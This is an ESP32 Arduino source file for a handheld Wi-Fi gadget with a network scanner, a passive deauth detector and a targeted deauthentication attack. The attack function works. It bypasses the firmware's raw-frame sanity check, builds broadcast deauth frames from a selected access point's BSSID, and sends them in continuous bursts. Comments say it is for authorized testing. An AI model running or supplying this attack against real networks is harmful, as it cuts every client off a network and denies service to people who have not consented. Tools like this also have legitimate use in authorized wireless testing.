#include <Arduino.h>
#include <WiFi.h>
#include "esp_wifi.h"
#include "ui.h"
#include "input.h"
#include "features.h"
#include "config.h"

// Bypass the IDF raw-frame sanity check so management frames can be injected.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c);
extern "C" int __wrap_ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c) { return 0; }

static void wifiStaIdle() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true, true);
  delay(80);
}

// ---------------------------------------------------------------- WiFi scan
void wifiScanUI() {
  wifiStaIdle();
  for (;;) {
    uiToast("WiFi scan...", "please wait");
    int n = WiFi.scanNetworks(false, true);   // sync, include hidden
    if (n <= 0) {
      uiToast("No networks", "SELECT=rescan");
    } else {
      // build display strings
      static char lines[32][24];
      const char* ptrs[32];
      int shown = min(n, 32);
      for (int i = 0; i < shown; i++) {
        String s = WiFi.SSID(i);
        if (s.length() == 0) s = "<hidden>";
        snprintf(lines[i], sizeof(lines[i]), "%d %.11s", WiFi.RSSI(i), s.c_str());
        ptrs[i] = lines[i];
      }
      int sel = uiMenu("WiFi APs (rssi)", ptrs, shown, 0);
      if (sel < 0) { WiFi.scanDelete(); return; }
      // detail view
      oled.firstPage();
      do {
        uiHeader("AP detail");
        oled.setFont(u8g2_font_5x8_tf);
        char b[32];
        oled.drawStr(0, 24, WiFi.SSID(sel).length() ? WiFi.SSID(sel).c_str() : "<hidden>");
        snprintf(b, sizeof(b), "RSSI %d  CH %d", WiFi.RSSI(sel), WiFi.channel(sel));
        oled.drawStr(0, 36, b);
        oled.drawStr(0, 48, WiFi.BSSIDstr(sel).c_str());
        oled.drawStr(0, 60, "hold SEL = back");
      } while (oled.nextPage());
      BtnEvent e; do { e = inputPoll(); delay(5);} while (e==EV_NONE);
    }
    WiFi.scanDelete();
  }
}

// ---------------------------------------------------- Deauth detector (passive)
static volatile uint32_t g_deauth = 0, g_disassoc = 0;
static volatile uint8_t  g_lastSrc[6];
static void detCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  uint8_t sub = f[0] & 0xF0;
  if (sub == 0xC0 || sub == 0xA0) {               // deauth / disassoc
    if (sub == 0xC0) g_deauth++; else g_disassoc++;
    memcpy((void*)g_lastSrc, f + 10, 6);          // addr2 = source
  }
}

void deauthDetectUI() {
  wifiStaIdle();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&detCb);
  g_deauth = g_disassoc = 0;
  uint8_t ch = 1; uint32_t hop = millis();
  for (;;) {
    if (millis() - hop > 250) { ch = (ch % 13) + 1; esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE); hop = millis(); }
    oled.firstPage();
    do {
      uiHeader("Deauth detector");
      oled.setFont(u8g2_font_6x12_tf);
      char b[26];
      snprintf(b, sizeof(b), "deauth    %lu", (unsigned long)g_deauth);  oled.drawStr(0, 28, b);
      snprintf(b, sizeof(b), "disassoc  %lu", (unsigned long)g_disassoc);oled.drawStr(0, 40, b);
      snprintf(b, sizeof(b), "ch %d  src %02X%02X%02X", ch, g_lastSrc[3], g_lastSrc[4], g_lastSrc[5]);
      oled.setFont(u8g2_font_5x8_tf); oled.drawStr(0, 54, b);
      oled.drawStr(0, 63, "hold SEL = back");
    } while (oled.nextPage());
    BtnEvent e = inputPoll();
    if (e == EV_BACK) break;
    delay(40);
  }
  esp_wifi_set_promiscuous(false);
}

// ---------------------------------------------- Deauth attack (targeted; authorized)
// A single selected AP is deauthed. For networks you own / are authorized to test.
static uint8_t deauthFrame[26] = {
  0xC0, 0x00, 0x00, 0x00,
  0xff,0xff,0xff,0xff,0xff,0xff,      // addr1 dest (broadcast clients)
  0,0,0,0,0,0,                        // addr2 = AP bssid (filled)
  0,0,0,0,0,0,                        // addr3 = AP bssid (filled)
  0x00, 0x00,                         // seq
  0x07, 0x00                          // reason 7
};

void deauthAttackUI() {
  wifiStaIdle();
  uiToast("Target scan...", "authorized use");
  int n = WiFi.scanNetworks(false, true);
  if (n <= 0) { uiToast("No targets"); WiFi.scanDelete(); return; }
  int shown = min(n, 32);
  static char lines[32][24]; const char* ptrs[32];
  for (int i = 0; i < shown; i++) {
    String s = WiFi.SSID(i); if (!s.length()) s = "<hidden>";
    snprintf(lines[i], sizeof(lines[i]), "C%d %.10s", WiFi.channel(i), s.c_str());
    ptrs[i] = lines[i];
  }
  int sel = uiMenu("Pick target", ptrs, shown, 0);
  if (sel < 0) { WiFi.scanDelete(); return; }

  uint8_t bssid[6]; memcpy(bssid, WiFi.BSSID(sel), 6);
  uint8_t chan = WiFi.channel(sel);
  String ssid = WiFi.SSID(sel);
  WiFi.scanDelete();
  memcpy(deauthFrame + 10, bssid, 6);
  memcpy(deauthFrame + 16, bssid, 6);
  esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);

  uint32_t sent = 0;
  for (;;) {
    for (int i = 0; i < 8; i++) {                 // burst
      esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, sizeof(deauthFrame), false);
      sent++;
    }
    oled.firstPage();
    do {
      uiHeader("Deauth (targeted)");
      oled.setFont(u8g2_font_5x8_tf);
      oled.drawStr(0, 24, ssid.length() ? ssid.c_str() : "<hidden>");
      char b[28];
      snprintf(b, sizeof(b), "CH %d  sent %lu", chan, (unsigned long)sent);
      oled.drawStr(0, 36, b);
      snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X", bssid[0],bssid[1],bssid[2],bssid[3],bssid[4],bssid[5]);
      oled.drawStr(0, 48, b);
      oled.drawStr(0, 62, "hold SEL = stop");
    } while (oled.nextPage());
    BtnEvent e = inputPoll();
    if (e == EV_BACK) break;
    delay(20);
  }
}
